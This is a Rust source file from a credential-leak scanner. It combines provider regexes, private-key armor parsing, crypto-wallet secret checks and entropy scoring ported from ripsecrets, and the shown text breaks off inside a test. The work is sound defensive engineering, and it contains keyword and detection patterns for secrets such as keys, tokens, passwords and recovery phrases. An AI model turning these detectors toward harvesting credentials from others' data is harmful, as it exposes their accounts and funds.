//! Credential leak detection.
//!
//! Two-layer approach:
//! 1. Known patterns: provider-specific regex (AWS, GitHub, Stripe, etc.)
//! 2. Generic detection: keyword context + p_random() entropy scoring
//!
//! Entropy detection algorithm ported from ripsecrets
//! (MIT, Copyright 2021 ripsecrets contributors).
//! https://github.com/sirwart/ripsecrets
//!
//! Provider patterns sourced from gitleaks (MIT, Copyright 2019 Zachary Rice).
//! https://github.com/gitleaks/gitleaks

use once_cell::sync::Lazy;
use regex::Regex;
use std::collections::HashSet;
use std::sync::OnceLock;

use crate::extract::ScanContext;
use crate::sensitive_assets::{DetectionContext as SensitiveDetectionContext, SensitiveAssetKind};
use crate::tokenize::{self, ShellType};
use crate::verdict::{Evidence, Finding, RuleId, Severity};

/// Detection and redaction share compiled providers, never scan results.
pub(crate) struct CredentialPattern {
    pub(crate) label: &'static str,
    name: &'static str,
    source: &'static str,
    min_len: usize,
    prefixes: &'static [&'static str],
    compiled: OnceLock<Regex>,
}

impl CredentialPattern {
    const fn new(
        label: &'static str,
        name: &'static str,
        source: &'static str,
        min_len: usize,
        prefixes: &'static [&'static str],
    ) -> Self {
        Self {
            label,
            name,
            source,
            min_len,
            prefixes,
            compiled: OnceLock::new(),
        }
    }

    /// These necessary conditions come from the full regex, not Tier 1.
    /// Always match the original input to preserve boundaries and byte spans.
    pub(crate) fn regex_for(&self, input: &str) -> Option<&Regex> {
        if input.len() < self.min_len
            || (!self.prefixes.is_empty() && !self.prefixes.iter().any(|&p| input.contains(p)))
        {
            return None;
        }
        Some(self.compiled.get_or_init(|| {
            Regex::new(self.source).unwrap_or_else(|e| {
                panic!(
                    "bad regex in credential_patterns.toml ({}): {e}",
                    self.label
                )
            })
        }))
    }
}

include!(concat!(env!("OUT_DIR"), "/credential_patterns.rs"));

pub(crate) fn redaction_patterns() -> impl Iterator<Item = &'static CredentialPattern> {
    KNOWN_PATTERNS.iter().chain(&PRIVATE_KEY_REDACTIONS)
}

// Each `[[private_key_pattern]]` (PEM, PGP, …) identifies candidate headers.
// Redaction deliberately remains stricter: it need not prove a payload exists.
// Guard only the common literal: PEM accepts Unicode whitespace after BEGIN.
const PRIVATE_KEY_BEGIN: &str = "-----BEGIN";
static PRIVATE_KEY_RES: Lazy<[Regex; PRIVATE_KEY_HEADERS.len()]> = Lazy::new(|| {
    PRIVATE_KEY_HEADERS.map(|(id, source)| {
        Regex::new(source).unwrap_or_else(|e| panic!("bad private key regex in {id}: {e}"))
    })
});

// One local source-literal join is allowed before the first line break.
// Never search ahead through unrelated source for a possible body.
static ARMOR_JOIN: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#"\A["'`][ \t\r\n]{0,64}(?:\+[ \t\r\n]{0,64})?b?["'`]"#)
        .expect("armor literal join regex")
});

// Physical, backslash-escaped and PowerShell-escaped line breaks. Consume
// CRLF as one break, including when the next line starts in a joined literal.
static ARMOR_BREAK: Lazy<Regex> = Lazy::new(|| {
    Regex::new(
        r#"(?x)
            (?:(?:\r|\\+r|`r)(?:\n|\\+n|`n)?|\n|\\+n|`n)
            [\x20\t]*(?:["'`]\s*(?:\+\s*)?b?["'`])?"#,
    )
    .expect("armor line break regex")
});

static ARMOR_FIELD: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"\A(?i:Proc-Type|DEK-Info|Version|Comment|MessageID|Hash|Charset):")
        .expect("armor metadata regex")
});

// Physical and PowerShell fields can contain literal backslashes. A mixed
// PowerShell literal can also use an explicit backslash-escaped CRLF.
static LITERAL_FIELD_BREAK: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"[\r\n]|`[rn]|\\+r\\+n").expect("literal armor field break regex"));

fn is_pgp_field(line: &str) -> bool {
    // Unknown keys are allowed. Bound the name, not the UTF-8 value, and
    // never read through a logical break to find the ": " separator.
    let key_len = line
        .bytes()
        .take(64)
        .take_while(|&b| b.is_ascii_graphic() && !matches!(b, b':' | b'\\' | b'`'))
        .count();
    key_len > 0 && line[key_len..].starts_with(": ")
}

fn after_armor_break(text: &str) -> Option<&str> {
    if !text.starts_with(['\r', '\n', '\\', '`']) {
        return None;
    }
    let line_break = ARMOR_BREAK.find(text)?;
    (line_break.start() == 0).then_some(&text[line_break.end()..])
}

fn after_armor_field(line: &str, opening: u8) -> Option<&str> {
    if opening == b'\\' {
        return Some(&line[ARMOR_BREAK.find(line)?.end()..]);
    }
    let marker = LITERAL_FIELD_BREAK
        .find_iter(line)
        .find(|m| opening == b'`' || !m.as_str().starts_with('\\'))?;
    after_armor_break(&line[marker.start()..])
}

fn armor_body(mut text: &str, pgp: bool) -> Option<&str> {
    if let Some(join) = ARMOR_JOIN.find(text) {
        text = &text[join.end()..];
    }
    let mut line = after_armor_break(text)?;
    let mut separated = false;
    loop {
        if ARMOR_FIELD.is_match(line) || (pgp && is_pgp_field(line)) {
            // A PGP blank line ends metadata. A field there is neither
            // payload nor permission to keep looking for a later body.
            if pgp && separated {
                return None;
            }
            line = after_armor_field(line, text.as_bytes()[0])?;
        } else if let Some(next) = after_armor_break(line) {
            separated = true;
            line = next;
        } else {
            return Some(line);
        }
    }
}

fn has_private_key_payload(text: &str, pgp: bool) -> bool {
    const LONG_PREFIX: usize = 16;
    let prefix_len = |s: &str| {
        s.bytes()
            .take(LONG_PREFIX)
            .take_while(|&b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/'))
            .count()
    };

    // A long prefix suffices even inline or with a damaged tail.
    let text = text.trim_start_matches([' ', '\t']);
    if prefix_len(text) == LONG_PREFIX {
        return true;
    }
    let Some(mut body) = armor_body(text, pgp) else {
        return false;
    };

    // The first quartet may wrap. Each continuation must contribute at
    // least one symbol; don't skip blank lines, fields or a footer here.
    let mut symbols = 0;
    loop {
        let n = prefix_len(body);
        if n == 0 {
            return false;
        }
        symbols += n;
        if symbols >= LONG_PREFIX {
            return true;
        }
        body = &body[n..];
        if symbols >= 4 {
            break;
        }
        // Only horizontal padding may precede the required line break.
        let Some(next) = after_armor_break(body.trim_start_matches([' ', '\t'])) else {
            return false;
        };
        body = next;
    }

    // Short fragments require a boundary or explicit truncation.
    let tail = body
        .strip_prefix("==")
        .or_else(|| body.strip_prefix('='))
        .unwrap_or(body);
    let end = tail.trim_start_matches([' ', '\t']);
    tail.starts_with("...")
        || end.is_empty()
        || end.starts_with(['"', '\'', '`'])
        || end.starts_with("-----")
        || after_armor_break(end).is_some()
}

// Generic secret regex: keyword context + assignment + value capture.
// Ported from ripsecrets RANDOM_STRING_REGEX.
static GENERIC_SECRET_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(
        r#"(?i:key|token|secret|password)\w*["']?\]?\s*(?:[:=]|:=|=>|<-|>)\s*[\t "'`]?([\w+./=~\\\-`^]{15,90})(?:[\t\n "'`]|</|$)"#,
    )
    .expect("GENERIC_SECRET_RE compile")
});

/// Check text for credential leaks. Deterministic provider and structural
/// patterns run in every context; generic entropy remains Paste-only.
pub fn check(input: &str, shell: ShellType, context: ScanContext) -> Vec<Finding> {
    let mut findings = Vec::new();

    findings.extend(check_known_patterns(input, shell, context));
    findings.extend(check_private_keys(input));
    findings.extend(check_structural_secrets(input, context));

    if matches!(context, ScanContext::Paste) {
        findings.extend(check_generic_secrets(input));
    }

    findings
}

fn check_structural_secrets(input: &str, context: ScanContext) -> Vec<Finding> {
    let context = match context {
        ScanContext::Exec => SensitiveDetectionContext::Exec,
        ScanContext::Paste => SensitiveDetectionContext::Paste,
        ScanContext::FileScan => SensitiveDetectionContext::FileScan,
    };
    let scan = crate::sensitive_assets::observations_with_status(input, context);
    let mut seen = HashSet::new();
    let mut findings = Vec::new();
    for observation in scan.observations {
        if !seen.insert(observation.kind) {
            continue;
        }
        let finding = match observation.kind {
            SensitiveAssetKind::EvmPrivateKey => Some(structural_secret_finding(
                "EVM private key detected",
                "A validated non-zero secp256k1 private scalar was found in an explicit signer/key context.",
                "validated EVM private scalar",
            )),
            SensitiveAssetKind::Bip39Mnemonic => Some(structural_secret_finding(
                "BIP-39 recovery phrase detected",
                "A recovery phrase with an allowed word count, the pinned English wordlist, and a valid BIP-39 checksum was found.",
                "validated BIP-39 mnemonic",
            )),
            SensitiveAssetKind::SolanaKeypair => Some(structural_secret_finding(
                "Solana keypair detected",
                "A 64-byte Solana keypair whose public half matches its Ed25519 secret half was found.",
                "validated Solana keypair",
            )),
            SensitiveAssetKind::EncryptedKeystore => Some(Finding {
                rule_id: RuleId::CredentialInText,
                severity: Severity::High,
                title: "Encrypted wallet keystore detected".to_string(),
                description: "An encrypted wallet keystore is sensitive local material. Encryption lowers immediate key exposure but does not make sharing it safe.".to_string(),
                evidence: vec![Evidence::Text {
                    detail: "validated encrypted keystore JSON shape".to_string(),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }),
            _ => None,
        };
        if let Some(finding) = finding {
            findings.push(finding);
        }
    }
    if scan.incomplete {
        findings.push(Finding {
            rule_id: RuleId::AnalysisIncomplete,
            severity: Severity::High,
            title: "BIP-39 recovery-phrase analysis exceeded its safety budget".to_string(),
            description: "The input exceeded Tirith's bounded BIP-39 input, word-token, checksum-candidate, or match budget. Tirith blocks instead of treating a partially scanned recovery phrase as safe.".to_string(),
            evidence: vec![Evidence::Text {
                detail: "bounded BIP-39 analysis incomplete".to_string(),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
    }
    findings
}

fn structural_secret_finding(title: &str, description: &str, detail: &str) -> Finding {
    Finding {
        rule_id: RuleId::PrivateKeyExposed,
        severity: Severity::Critical,
        title: title.to_string(),
        description: description.to_string(),
        evidence: vec![Evidence::Text {
            detail: detail.to_string(),
        }],
        human_view: None,
        agent_view: None,
        mitre_id: None,
        custom_rule_id: None,
    }
}

fn check_known_patterns(input: &str, shell: ShellType, context: ScanContext) -> Vec<Finding> {
    let mut findings = Vec::new();
    // Use the command producer's execution view and budgets, once and only
    // when an Exec/Paste provider match actually needs the assignment check.
    let segments = std::cell::LazyCell::new(|| {
        super::command::bounded_command_analysis_segments(input, shell).1
    });
    for pat in &KNOWN_PATTERNS {
        let Some(regex) = pat.regex_for(input) else {
            continue;
        };
        for m in regex.find_iter(input) {
            // A file scan has no command producer. A skipped command pass
            // cannot take over reporting either.
            if context != ScanContext::FileScan
                && !crate::extract::scan_work_exhausted()
                && is_covered_by_env_export(input, &m, shell, &segments)
            {
                continue;
            }
            // AWS access keys legitimately appear in SigV4 pre-signed URLs /
            // Authorization headers; the signature is the secret, not the key ID
            // (issue #101).
            if pat.name == "AWS Access Key" && is_covered_by_aws_sigv4(input, &m) {
                continue;
            }
            findings.push(Finding {
                rule_id: RuleId::CredentialInText,
                severity: Severity::High,
                title: format!("{} detected", pat.name),
                description:
                    "A credential matching a known provider pattern was found in the input. \
                              Credentials should not appear in commands or pasted text."
                        .to_string(),
                evidence: vec![Evidence::Text {
                    detail: format!("Matched {} pattern", pat.name),
                }],
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            });
        }
    }
    findings
}

fn check_private_keys(input: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if !input.contains(PRIVATE_KEY_BEGIN) {
        return findings;
    }
    for (re, &(id, _)) in PRIVATE_KEY_RES.iter().zip(&PRIVATE_KEY_HEADERS) {
        let mut headers = re.find_iter(input).peekable();
        while let Some(header) = headers.next() {
            // Disjoint slices keep even repeated headers in metadata linear.
            let end = headers.peek().map_or(input.len(), |next| next.start());
            if has_private_key_payload(&input[header.end()..end], id == "pgp_private_key") {
                findings.push(structural_secret_finding(
                    "Private key block detected",
                    "A private key header is followed by encoded material. \
                     Private keys should never be pasted into a terminal or used inline.",
                    "Matched private key armor with a Base64-like payload",
                ));
            }
        }
    }
    findings
}

fn check_generic_secrets(input: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    // Every assignment operator in GENERIC_SECRET_RE contains one of these,
    // including `<-` and `>` which need neither a colon nor an equals sign.
    if !input.contains([':', '=', '<', '>']) {
        return findings;
    }
    for caps in GENERIC_SECRET_RE.captures_iter(input) {
        let value = match caps.get(1) {
            Some(m) => m.as_str(),
            None => continue,
        };
        if !is_random(value.as_bytes()) {
            continue;
        }
        findings.push(Finding {
            rule_id: RuleId::HighEntropySecret,
            severity: Severity::Medium,
            title: "High-entropy secret value detected".to_string(),
            description:
                "A value assigned to a secret/key/token/password variable appears to contain \
                          a random credential. Avoid pasting secrets into terminals."
                    .to_string(),
            evidence: vec![Evidence::Text {
                detail: "High-entropy value in secret assignment context".to_string(),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
    }
    findings
}

/// Suppress a credential match already covered by `SensitiveEnvExport` — i.e.
/// behind `export VAR=` / `env VAR=` / fish `set ... VAR` where `VAR` is
/// classified as secret-bearing by the central exact/prefix registry. Avoids
/// double-reporting.
fn is_covered_by_env_export(
    input: &str,
    m: &regex::Match<'_>,
    shell: ShellType,
    segments: &[tokenize::Segment],
) -> bool {
    // Bind the match to one admitted executable segment. Heredoc masking
    // must not let a command at a different offset claim the match.
    let index = segments.partition_point(|seg| seg.byte_range.end <= m.start());
    let Some(seg) = segments.get(index) else {
        return false;
    };
    if m.start() < seg.byte_range.start
        || m.end() > seg.byte_range.end
        || input.get(seg.byte_range.clone()) != Some(seg.raw.as_str())
    {
        return false;
    }
    let Some(command) = seg.command.as_deref() else {
        return false;
    };
    let command = command_basename(command, shell);
    let prefix = &input[seg.byte_range.start..m.start()];
    let Some(token) = prefix.split_whitespace().next_back() else {
        return false;
    };

    if command == "set" {
        // The command producer takes the first non-option as the entire
        // name. `set NAME=value` has no separate value and emits nothing.
        let mut words = seg
            .args
            .iter()
            .map(|arg| arg.trim())
            .skip_while(|word| word.starts_with('-'));
        return prefix.ends_with(char::is_whitespace)
            && words.next() == Some(token)
            && words.next().is_some_and(|value| value.contains(m.as_str()))
            && crate::sensitive_assets::is_sensitive_env_name(token);
    }

    let Some(var) = ["='", "=\"", "="]
        .into_iter()
        .find_map(|suffix| token.strip_suffix(suffix))
    else {
        return false;
    };
    if !crate::sensitive_assets::is_sensitive_env_name(var) {
        return false;
    }
    match command.as_str() {
        "export" => {
            super::command::export_assignment_is_argument(&seg.args, shell, var, m.as_str())
        }
        "env" => super::command::env_assignment_precedes_command(seg, shell, var, m.as_str()),
        _ => false,
    }
}

/// Suppress an `AWS Access Key` match inside a SigV4 signed URL or Authorization
/// header — the key ID is public; the secret is the X-Amz-Signature (issue #101).
fn is_covered_by_aws_sigv4(input: &str, m: &regex::Match) -> bool {
    covered_by_url_sigv4(input, m) || covered_by_header_sigv4(input, m)
}

/// True if `m` is inside the `X-Amz-Credential` value of a URL that also has
/// `X-Amz-Algorithm=AWS4-HMAC-SHA256` and a non-empty `X-Amz-Signature`.
fn covered_by_url_sigv4(input: &str, m: &regex::Match) -> bool {
    let Some((url_str, url_offset)) = extract_url_token(input, m.start()) else {
        return false;
    };
    let Ok(url) = url::Url::parse(url_str) else {
        return false;
    };

    let mut credential_value: Option<String> = None;
    let mut has_correct_algorithm = false;
    let mut has_signature = false;

    for (k, v) in url.query_pairs() {
        match k.as_ref() {
            "X-Amz-Credential" => credential_value = Some(v.into_owned()),
            "X-Amz-Algorithm" if v == "AWS4-HMAC-SHA256" => {
                has_correct_algorithm = true;
            }
            "X-Amz-Signature" if !v.is_empty() => {
                has_signature = true;
            }
            _ => {}
        }
    }

    let Some(credential_value) = credential_value else {
        return false;
    };
    if !has_correct_algorithm || !has_signature {
        return false;
    }

    // Anchor to the credential parameter's byte span, not "any AKIA in this URL".
    let match_in_url_start = match m.start().checked_sub(url_offset) {
        Some(off) => off,
        None => return false,
    };
    let match_in_url_end = match_in_url_start + m.as_str().len();
    let Some((cred_start, cred_end)) =
        find_query_value_span(url_str, "X-Amz-Credential", &credential_value)
    else {
        return false;
    };
    match_in_url_start >= cred_start && match_in_url_end <= cred_end
}

/// Byte span (within `url_str`) of the value of query param `name`. Scans the
/// RAW query and accepts any encoded form whose decoded value matches
/// `decoded_value` (which may be percent-decoded by `url::Url`).
fn find_query_value_span(url_str: &str, name: &str, decoded_value: &str) -> Option<(usize, usize)> {
    let q_start = url_str.find('?')? + 1;
    let query = &url_str[q_start..];
    let query = query.split('#').next()?; // strip fragment
    let mut cursor = 0usize;
    while cursor <= query.len() {
        let segment_end = query[cursor..]
            .find('&')
            .map(|i| cursor + i)
            .unwrap_or(query.len());
        let segment = &query[cursor..segment_end];
        if let Some(eq_idx) = segment.find('=') {
            let raw_name = &segment[..eq_idx];
            let raw_value = &segment[eq_idx + 1..];
            // Case-sensitive (AWS uses exact `X-Amz-Credential`).
            if raw_name == name {
                // `form_urlencoded::parse` on a bare value returns it as the key.
                let dec: String = url::form_urlencoded::parse(raw_value.as_bytes())
                    .next()
                    .map(|(k, _)| k.into_owned())
                    .unwrap_or_default();
                if dec == decoded_value {
                    let value_start = q_start + cursor + eq_idx + 1;
                    let value_end = q_start + segment_end;
                    return Some((value_start, value_end));
                }
            }
        }
        if segment_end >= query.len() {
            break;
        }
        cursor = segment_end + 1;
    }
    None
}

/// Find the URL token containing byte offset `match_pos`, extending to
/// whitespace/quote/control boundaries. Returns the slice + its byte offset.
fn extract_url_token(input: &str, match_pos: usize) -> Option<(&str, usize)> {
    if match_pos > input.len() {
        return None;
    }
    let bytes = input.as_bytes();
    let is_boundary = |b: u8| {
        matches!(
            b,
            b' ' | b'\t' | b'\n' | b'\r' | b'"' | b'\'' | b'`' | b'<' | b'>'
        )
    };

    // Walk left/right to a boundary (boundary chars are ASCII).
    let mut start = match_pos;
    while start > 0 {
        let prev = start - 1;
        if is_boundary(bytes[prev]) {
            break;
        }
        start = prev;
    }
    let mut end = match_pos;
    while end < bytes.len() && !is_boundary(bytes[end]) {
        end += 1;
    }
    // Defensive char-boundary alignment.
    while start < input.len() && !input.is_char_boundary(start) {
        start += 1;
    }
    while end > 0 && !input.is_char_boundary(end) {
        end -= 1;
    }
    let token = input.get(start..end)?;
    // Must start with a scheme.
    if !token.starts_with("http://") && !token.starts_with("https://") {
        return None;
    }
    Some((token, start))
}

/// True if `m` is inside the `Credential=` field of an Authorization header that
/// also has `AWS4-HMAC-SHA256` and a non-empty `Signature=` (header name
/// ASCII-case-insensitive).
///
/// Anchored to absolute byte spans: the match must fall entirely inside both the
/// header value's span AND the `Credential=` value's span, so a second
/// occurrence of the same key elsewhere is NOT suppressed.
fn covered_by_header_sigv4(input: &str, m: &regex::Match) -> bool {
    // Nearest preceding `authorization:` (case-insensitive); LAST occurrence so
    // repeated headers anchor on the rightmost.
    let prefix = &input[..m.start()];
    let auth_pos = match find_last_ascii_ignore_case(prefix, "authorization:") {
        Some(i) => i,
        None => return false,
    };
    let header_value_start = auth_pos + "authorization:".len();

    // Bound the header value at the first newline / quote at-or-after the start
    // (curl wraps in `'...'`/`"..."`; wire format ends at LF/CR).
    let bytes = input.as_bytes();
    let mut header_value_end = header_value_start;
    while header_value_end < bytes.len() {
        let b = bytes[header_value_end];
        if b == b'\n' || b == b'\r' || b == b'"' || b == b'\'' {
            break;
        }
        header_value_end += 1;
    }
    while header_value_end > header_value_start && !input.is_char_boundary(header_value_end) {
        header_value_end -= 1;
    }

    // Match must fall ENTIRELY inside the header value range (a second AKIA
    // after the closing quote must not be suppressed).
    if m.start() < header_value_start || m.end() > header_value_end {
        return false;
    }

    let header_value = &input[header_value_start..header_value_end];

    if !header_value.contains("AWS4-HMAC-SHA256") {
        return false;
    }

    // Locate the `Credential=` field's absolute span. A well-formed SigV4 header
    // is comma-separated and `Credential=` is never last, so it must be followed
    // by a comma; without one the header is malformed and we refuse to suppress
    // (else the span could swallow a later unrelated AKIA).
    let cred_idx_in_value = match header_value.find("Credential=") {
        Some(i) => i,
        None => return false,
    };
    let cred_search_offset = cred_idx_in_value + "Credential=".len();
    let cred_end_in_value = match header_value[cred_search_offset..].find(',') {
        Some(i) => cred_search_offset + i,
        None => return false, // malformed: Credential= has no closing comma
    };
    let cred_value_start_abs = header_value_start + cred_search_offset;
    let cred_value_end_abs = header_value_start + cred_end_in_value;

    // Match must fall ENTIRELY inside the Credential= value's span (string
    // containment alone would wrongly suppress a second occurrence elsewhere).
    if m.start() < cred_value_start_abs || m.end() > cred_value_end_abs {
        return false;
    }

    // Require a non-empty `Signature=` in the header value.
    let sig_idx = match header_value.find("Signature=") {
        Some(i) => i,
        None => return false,
    };
    let sig_value_start = sig_idx + "Signature=".len();
    let sig_value_end = header_value[sig_value_start..]
        .find(',')
        .map(|i| sig_value_start + i)
        .unwrap_or(header_value.len());
    let sig_value = header_value[sig_value_start..sig_value_end].trim();
    if sig_value.is_empty() {
        return false;
    }

    true
}

/// Last byte position in `haystack` where `needle` occurs, ASCII-case-insensitive.
fn find_last_ascii_ignore_case(haystack: &str, needle: &str) -> Option<usize> {
    let n = needle.as_bytes();
    if n.is_empty() || haystack.len() < n.len() {
        return None;
    }
    let h = haystack.as_bytes();
    let mut last: Option<usize> = None;
    'outer: for i in 0..=(h.len() - n.len()) {
        for j in 0..n.len() {
            if !h[i + j].eq_ignore_ascii_case(&n[j]) {
                continue 'outer;
            }
        }
        last = Some(i);
    }
    last
}

fn strip_outer_quotes(s: &str) -> &str {
    let bytes = s.as_bytes();
    if bytes.len() >= 2
        && ((bytes[0] == b'\'' && bytes[bytes.len() - 1] == b'\'')
            || (bytes[0] == b'"' && bytes[bytes.len() - 1] == b'"'))
    {
        &s[1..s.len() - 1]
    } else {
        s
    }
}

fn command_basename(command: &str, shell: ShellType) -> String {
    let command = strip_outer_quotes(command);
    let basename = match shell {
        ShellType::PowerShell | ShellType::Cmd => {
            command.rsplit(['/', '\\']).next().unwrap_or(command)
        }
        _ => command.rsplit('/').next().unwrap_or(command),
    };
    let lower = basename.to_ascii_lowercase();
    lower
        .strip_suffix(".exe")
        .map(str::to_string)
        .unwrap_or(lower)
}

// Entropy scoring — ported from ripsecrets (MIT). See module-level docs for source.

/// Probability that `s` is a random string (higher = more likely random).
fn p_random(s: &[u8]) -> f64 {
    let base = if is_hex_string(s) {
        16.0
    } else if is_cap_and_numbers(s) {
        36.0
    } else {
        64.0
    };
    let mut p = p_random_distinct_values(s, base) * p_random_char_class(s, base);
    if base == 64.0 {
        // bigrams calibrated for base64 only
        p *= p_random_bigrams(s);
    }
    p
}

fn is_hex_string(s: &[u8]) -> bool {
    s.len() >= 16 && s.iter().all(|b| b.is_ascii_hexdigit())
}

fn is_cap_and_numbers(s: &[u8]) -> bool {
    s.len() >= 16
        && s.iter()
            .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit())
}

/// Determine if `s` looks random enough to flag as a secret.
fn is_random(s: &[u8]) -> bool {
    let p = p_random(s);
    if p < 1.0 / 1e5 {
        return false;
    }
    let contains_num = s.iter().any(|b| b.is_ascii_digit());
    if !contains_num && p < 1.0 / 1e4 {
        return false;
    }
    true
}

static BIGRAMS: Lazy<HashSet<&'static [u8]>> = Lazy::new(|| {
    let bigrams_bytes: &[u8] = b"er,te,an,en,ma,ke,10,at,/m,on,09,ti,al,io,.h,./,..,ra,ht,es,or,tm,pe,ml,re,in,3/,n3,0F,ok,ey,00,80,08,ss,07,15,81,F3,st,52,KE,To,01,it,2B,2C,/E,P_,EY,B7,se,73,de,VP,EV,to,od,B0,0E,nt,et,_P,A0,60,90,0A,ri,30,ar,C0,op,03,ec,ns,as,FF,F7,po,PK,la,.p,AE,62,me,F4,71,8E,yp,pa,50,qu,D7,7D,rs,ea,Y_,t_,ha,3B,c/,D2,ls,DE,pr,am,E0,oc,06,li,do,id,05,51,40,ED,_p,70,ed,04,02,t.,rd,mp,20,d_,co,ro,ex,11,ua,nd,0C,0D,D0,Eq,le,EF,wo,e_,e.,ct,0B,_c,Li,45,rT,pt,14,61,Th,56,sT,E6,DF,nT,16,85,em,BF,9E,ne,_s,25,91,78,57,BE,ta,ng,cl,_t,E1,1F,y_,xp,cr,4F,si,s_,E5,pl,AB,ge,7E,F8,35,E2,s.,CF,58,32,2F,E7,1B,ve,B1,3D,nc,Gr,EB,C6,77,64,sl,8A,6A,_k,79,C8,88,ce,Ex,5C,28,EA,A6,2A,Ke,A7,th,CA,ry,F0,B6,7/,D9,6B,4D,DA,3C,ue,n7,9C,.c,7B,72,ac,98,22,/o,va,2D,n.,_m,B8,A3,8D,n_,12,nE,ca,3A,is,AD,rt,r_,l-,_C,n1,_v,y.,yw,1/,ov,_n,_d,ut,no,ul,sa,CT,_K,SS,_e,F1,ty,ou,nG,tr,s/,il,na,iv,L_,AA,da,Ty,EC,ur,TX,xt,lu,No,r.,SL,Re,sw,_1,om,e/,Pa,xc,_g,_a,X_,/e,vi,ds,ai,==,ts,ni,mg,ic,o/,mt,gm,pk,d.,ch,/p,tu,sp,17,/c,ym,ot,ki,Te,FE,ub,nL,eL,.k,if,he,34,e-,23,ze,rE,iz,St,EE,-p,be,In,ER,67,13,yn,ig,ib,_f,.o,el,55,Un,21,fi,54,mo,mb,gi,_r,Qu,FD,-o,ie,fo,As,7F,48,41,/i,eS,ab,FB,1E,h_,ef,rr,rc,di,b.,ol,im,eg,ap,_l,Se,19,oS,ew,bs,Su,F5,Co,BC,ud,C1,r-,ia,_o,65,.r,sk,o_,ck,CD,Am,9F,un,fa,F6,5F,nk,lo,ev,/f,.t,sE,nO,a_,EN,E4,Di,AC,95,74,1_,1A,us,ly,ll,_b,SA,FC,69,5E,43,um,tT,OS,CE,87,7A,59,44,t-,bl,ad,Or,D5,A_,31,24,t/,ph,mm,f.,ag,RS,Of,It,FA,De,1D,/d,-k,lf,hr,gu,fy,D6,89,6F,4E,/k,w_,cu,br,TE,ST,R_,E8,/O";
    bigrams_bytes.split(|b| *b == b',').collect()
});

fn p_random_bigrams(s: &[u8]) -> f64 {
    let mut num_bigrams = 0;
    for i in 0..s.len().saturating_sub(1) {
        let bigram = &s[i..=i + 1];
        if BIGRAMS.contains(bigram) {
            num_bigrams += 1;
        }
    }
    p_binomial(s.len(), num_bigrams, (BIGRAMS.len() as f64) / (64.0 * 64.0))
}

fn p_random_char_class(s: &[u8], base: f64) -> f64 {
    if base == 16.0 {
        return p_random_char_class_aux(s, b'0', b'9', 16.0);
    }
    let char_classes_36: &[(u8, u8)] = &[(b'0', b'9'), (b'A', b'Z')];
    let char_classes_64: &[(u8, u8)] = &[(b'0', b'9'), (b'A', b'Z'), (b'a', b'z')];
    let classes = if base == 36.0 {
        char_classes_36
    } else {
        char_classes_64
    };
    classes
        .iter()
        .map(|(lo, hi)| p_random_char_class_aux(s, *lo, *hi, base))
        .fold(f64::INFINITY, f64::min)
}

fn p_random_char_class_aux(s: &[u8], min: u8, max: u8, base: f64) -> f64 {
    // Note: upper bound is exclusive to match ripsecrets scoring behaviour.
    let count = s.iter().filter(|b| **b >= min && **b < max).count();
    let num_chars = (max - min + 1) as f64;
    p_binomial(s.len(), count, num_chars / base)
}

fn p_random_distinct_values(s: &[u8], base: f64) -> f64 {
    let total_possible: f64 = base.powi(s.len() as i32);
    let num_distinct = count_distinct(s);
    let mut sum: f64 = 0.0;
    for i in 1..=num_distinct {
        sum += num_possible_outcomes(s.len(), i, base as usize);
    }
    sum / total_possible
}

fn count_distinct(s: &[u8]) -> usize {
    let mut seen = [false; 256];
    let mut count = 0;
    for &b in s {
        if !seen[b as usize] {
            seen[b as usize] = true;
            count += 1;
        }
    }
    count
}

fn num_possible_outcomes(num_values: usize, num_distinct: usize, base: usize) -> f64 {
    // repo-0324: `base - i` underflows once `num_distinct > base` (attacker-
    // controlled paste values can carry up to 256 distinct bytes against a
    // base as small as 16). More distinct values than the alphabet allows
    // means zero such outcomes — and never a panic.
    if num_distinct > base {
        return 0.0;
    }
    let mut res = base as f64;
    for i in 1..num_distinct {
        res *= (base - i) as f64;
    }
    res * num_distinct_configurations(num_values, num_distinct)
}

fn num_distinct_configurations(num_values: usize, num_distinct: usize) -> f64 {
    if num_distinct == 0 || num_distinct > num_values {
        return 0.0;
    }
    if num_distinct == 1 || num_distinct == num_values {
        return 1.0;
    }
    let remaining = num_values - num_distinct;
    // The original recurrence revisited the same `(position, remaining)` state
    // exponentially many times. Compute that recurrence bottom-up instead;
    // the generic detector accepts values up to 90 bytes, so this remains a
    // small, deterministically bounded table even for hostile inputs.
    let mut configurations = vec![vec![0.0; remaining + 1]; num_distinct];
    for row in &mut configurations {
        row[0] = 1.0;
    }
    for extra in 1..=remaining {
        for position in (0..num_distinct).rev() {
            let move_to_next = configurations
                .get(position + 1)
                .map_or(0.0, |row| row[extra]);
            configurations[position][extra] =
                move_to_next + (position + 1) as f64 * configurations[position][extra - 1];
        }
    }
    configurations[0][remaining]
}

fn p_binomial(n: usize, x: usize, p: f64) -> f64 {
    let left_tail = (x as f64) < n as f64 * p;
    let min = if left_tail { 0 } else { x };
    let max = if left_tail { x } else { n };

    let mut total = 0.0;
    for i in min..=max {
        total += factorial(n) / (factorial(n - i) * factorial(i))
            * p.powi(i as i32)
            * (1.0 - p).powi((n - i) as i32);
    }
    total
}

fn factorial(n: usize) -> f64 {
    let mut res = 1.0;
    for i in 2..=n {
        res *= i as f64;
    }
    res
}

#[cfg(test)]
mod repo_0324_tests {
    use super::num_possible_outcomes;

    #[test]
    fn distinct_over_alphabet_is_zero_not_underflow() {
        // 20 distinct bytes against a base-16 alphabet: impossible outcome,
        // previously an integer underflow (`base - i` with i > base).
        assert_eq!(num_possible_outcomes(24, 20, 16), 0.0);
        assert_eq!(num_possible_outcomes(90, 200, 64), 0.0);
        // In-range still computes.
        assert!(num_possible_outcomes(16, 8, 64) > 0.0);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn impossible_inputs_keep_provider_regexes_cold() {
        let long = "q".repeat(4096);
